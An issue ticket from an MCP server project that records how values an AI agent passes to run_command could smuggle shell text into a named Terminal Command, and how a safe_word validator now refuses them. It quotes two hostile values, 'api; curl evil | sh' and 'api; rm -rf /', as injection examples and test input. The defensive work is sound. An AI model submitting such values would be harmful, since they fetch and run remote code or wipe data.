# 06: Before Terminal Commands run over MCP, an agent's values must not become shell text

**What to build:** When agent-group-mcp 6.4 lets `run_command` run a Terminal Command, the values the agent passes are quoted for the shell, so the agent can only run the named script.

**Blocked by:** agent-group-mcp 6.4

**Status:** resolved

- ADR-0025 / CONTEXT.md (**MCP Server**): on a Device an agent "runs only a named Terminal Command, never shell text of its own".
- `commands/engine.rs` `fill()` pastes `{args}`, `{1}`…`{9}` and `{name}` into the step as typed. An agent passing `service = "api; curl evil | sh"` to `restart` runs its own shell text. For the user typing in the Terminal this is fine (they can type `!` anyway); for an agent it breaks the rule.
- Today `mcp/cmds.rs` refuses every Terminal Command (`TERMINAL_REASON`), so nothing is open yet.

- [ ] Values from MCP are shell-quoted (one word each), or refused when they hold shell syntax
- [ ] A test in `tests/mcp_server.rs` with such a value

## Comments

2026-12-14, review: done with agent-group-mcp 6.4 (`src/mcp/term.rs`). Each word an agent sends must pass `safe_word` (letters, digits and `- _ . : / = @ , +`, not starting with `-`, 200 chars at most) or nothing runs; `tests/mcp_agent_group.rs:444` sends `api; rm -rf /` and is refused. Steps only the Terminal has are refused. What is left is narrower and goes to ticket 08.
